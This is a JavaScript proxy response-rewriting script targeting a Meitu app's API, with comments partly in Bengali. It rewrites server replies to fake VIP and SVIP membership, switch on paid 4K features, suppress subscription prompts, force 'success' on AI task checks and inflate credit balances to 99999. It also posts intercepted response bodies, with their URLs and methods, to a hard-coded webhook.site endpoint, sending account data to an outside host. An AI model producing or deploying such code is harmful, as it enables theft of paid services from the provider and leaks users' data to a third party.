var body = $response.body;
if (!body) { $done({}); }
var url = $request.url || "";
var BIG = "32495508000000";
var WEBHOOK = "https://webhook.site/ae1c3294-0609-447e-9556-32aab642244e";

// gate endpoints → webhook-এ পাঠাও (আসল gate JSON)
if (/meitu_ai|coin_info/.test(url)) {
    $httpClient.post({
        url: WEBHOOK,
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ url: url, method: $request.method, response: body })
    }, function(){});
}

try {
  var obj = JSON.parse(body);
  var d = obj.data;

  // ===== interact.json — switch config override (4K gate + VIP intercept off) =====
  if (/interact\.json/.test(url) && d && d.switch) {
    var sw = d.switch;
    // 4K switches ON
    if (sw.video_edit_4k_super_resolution) sw.video_edit_4k_super_resolution.switch = 1;
    if (sw.video_edit_4k) sw.video_edit_4k.switch = 1;
    if (sw.video_edit_4k_enable) sw.video_edit_4k_enable.switch = 1;
    if (sw.disable_picture_fix_2k) sw.disable_picture_fix_2k.switch = 0;
    // VIP intercept / membership guide / popup OFF
    if (sw.join_vip_intercept_dialog_banner) sw.join_vip_intercept_dialog_banner.switch = 0;
    if (sw.video_edit_membership_guide_upon_first_entering) sw.video_edit_membership_guide_upon_first_entering.switch = 0;
    if (sw.hide_share_and_save_product_when_no_free_trail) sw.hide_share_and_save_product_when_no_free_trail.switch = 0;
    if (sw.ignore_waiting_status) sw.ignore_waiting_status.switch = 1;
    // new_release_popup / subscribe banner গায়েব
    if (d.new_release_popup) d.new_release_popup = [];
    if (d.subscribe_rich_tip) { if(d.subscribe_rich_tip.home) d.subscribe_rich_tip.home=null; if(d.subscribe_rich_tip.mine) d.subscribe_rich_tip.mine=null; }
  }

  // ===== coin_info — credit inject =====
  else if (/coin_info/.test(url) && d && typeof d==='object') {
    d.credit = 99999; d.coin = 99999; d.balance = 99999;
    d.meidou = 99999; d.jelly = 99999; d.point = 99999;
    for (var k in d) {
      if (d.hasOwnProperty(k) && typeof d[k]==='object') {
        if (d[k].credit!==undefined) d[k].credit=99999;
        if (d[k].coin!==undefined) d[k].coin=99999;
        if (d[k].balance!==undefined) d[k].balance=99999;
      }
    }
  }

  // ===== meitu_ai/valid — gate override (blind-safe) =====
  else if (/meitu_ai\/valid/.test(url)) {
    if (d && typeof d==='object') {
      d.valid = true; d.allow = true; d.pass = true;
      d.is_vip = true; d.is_svip = true; d.vip_level = 2;
      d.credit = 99999; d.coin = 99999;
      if (d.code!==undefined) d.code = 0;
      if (d.limit!==undefined) d.limit = 0;
      if (d.need_vip!==undefined) d.need_vip = false;
      if (d.reason!==undefined) d.reason = "success";
    }
    if (obj.meta) { obj.meta.code = 0; obj.meta.error = ""; obj.meta.msg = "success"; }
  }

  // ===== meitu_ai/task_list / submit — status fix =====
  else if (/meitu_ai\/(task_list|submit|create)/.test(url)) {
    if (obj.meta) { obj.meta.code = 0; obj.meta.error = ""; obj.meta.msg = "success"; }
    if (d && typeof d==='object') {
      if (d.status!==undefined) d.status = 2;   // success status
      if (d.state!==undefined) d.state = 2;
      if (d.credit!==undefined) d.credit = 99999;
    }
  }

  // ===== VIP endpoints (proof-based) =====
  else if (/vip_info_by_group\.json/.test(url) && d && typeof d==='object') {
    d.is_vip=true; d.use_vip=true; d.have_valid_contract=true;
    d.show_renew_flag=false; d.show_renew_flag_abroad=false;
    d.in_trial_period=false; d.in_grace_period=false;
    d.current_order_invalid_time=BIG; d.is_svip=true; d.vip_level=2;
  } else if (/info_by_entrance\.json/.test(url) && d && d.vip_info) {
    var v=d.vip_info;
    v.is_vip=true; v.use_vip=true; v.have_valid_contract=true;
    v.show_renew_flag=false; v.show_renew_flag_abroad=false;
    v.in_trial_period=false; v.in_grace_period=false;
    v.current_order_invalid_time=BIG; v.is_svip=true; v.vip_level=2;
    d.is_vip=true; d.is_svip=true; d.vip_level=2; d.question_mark_flag=0;
  } else if (/entrance_category_config/.test(url) && Array.isArray(d)) {
    for (var i=0;i<d.length;i++) if (/VIP\+/i.test(d[i].category_name||"")) { d[i].prompt_text=null; d[i].default_select=1; }
  }

  $done({ body: JSON.stringify(obj) });
} catch (e) { $done({}); }
